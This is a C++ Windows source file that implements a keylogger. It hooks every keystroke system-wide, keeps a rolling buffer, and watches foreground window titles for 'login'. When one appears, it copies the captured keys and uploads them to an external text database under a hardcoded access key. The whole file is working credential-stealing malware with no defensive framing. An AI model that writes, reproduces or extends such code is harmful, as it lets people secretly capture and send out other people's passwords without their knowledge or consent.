#include "Textdb.hpp"
#include <windows.h>
#include <iostream>
#include <deque>
using namespace std;

const size_t temp_size = 30;
deque<char> temp, last_ans;
clock_t last_time, len;


char title[256];
LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
	KBDLLHOOKSTRUCT* pKeyInfo = (KBDLLHOOKSTRUCT*)lParam;
	if (nCode >= 0) {
		PKBDLLHOOKSTRUCT p = (PKBDLLHOOKSTRUCT)lParam;
		if (wParam == WM_KEYDOWN) {
//			std::cout << (char)MapVirtualKey(p->vkCode, MAPVK_VK_TO_CHAR);
			int key = p->vkCode;
			char ch;
			if (65 <= key && key <= 90) {
				ch = 'a' + (key - 65);
			} else if (96 <= key && key <= 105) {
				ch = '0' + (key - 96);
			} else if (48 <= key && key <= 57) {
				ch = '0' + (key - 48);
			}
			temp.push_back(ch);
			if (temp.size() > temp_size) {
				temp.pop_front();
			}
		}
	}
	return CallNextHookEx(NULL, nCode, wParam, lParam);
}

int main() {
	HHOOK hhkLowLevelKybd = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
	cout << "\033[?25lStarting\n";
//	freopen("mex.log", "w", stdout);
	cout << "Starting\n";
	MSG msg;
	bool running = true;

	while (running) {
		if (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE)) {
			TranslateMessage(&msg);
			DispatchMessage(&msg);
		}
		HWND hWnd = GetForegroundWindow();
		int length = GetWindowTextA(hWnd, title, sizeof(title));
		Sleep(1);
		if (last_ans.size() && clock() - last_time > 5000) {
			cout << "Somebody is logining!\n";
			string s;
			for (char c : last_ans) {
				cout << c;
				s += c;
			}
			cout << "\n";
			last_ans.clear();
			UpdateTextDB("Key_2HrUPqAvmpwoTWWwlvHMMirh", s);
		}
		for (int i = 5; i < length; i++) {
			if (title[i - 4] == 'l' && title[i - 3] == 'o' &&
				title[i - 2] == 'g' && title[i - 1] == 'i' && title[i] == 'n') {
				len = clock() - last_time;
				if (len <= 500) continue;
				if (len <= 5000) {
					last_ans.clear();
					continue;
				}
				last_time = clock();
				last_ans = temp;
			}
		}
	}
	return 0;
}
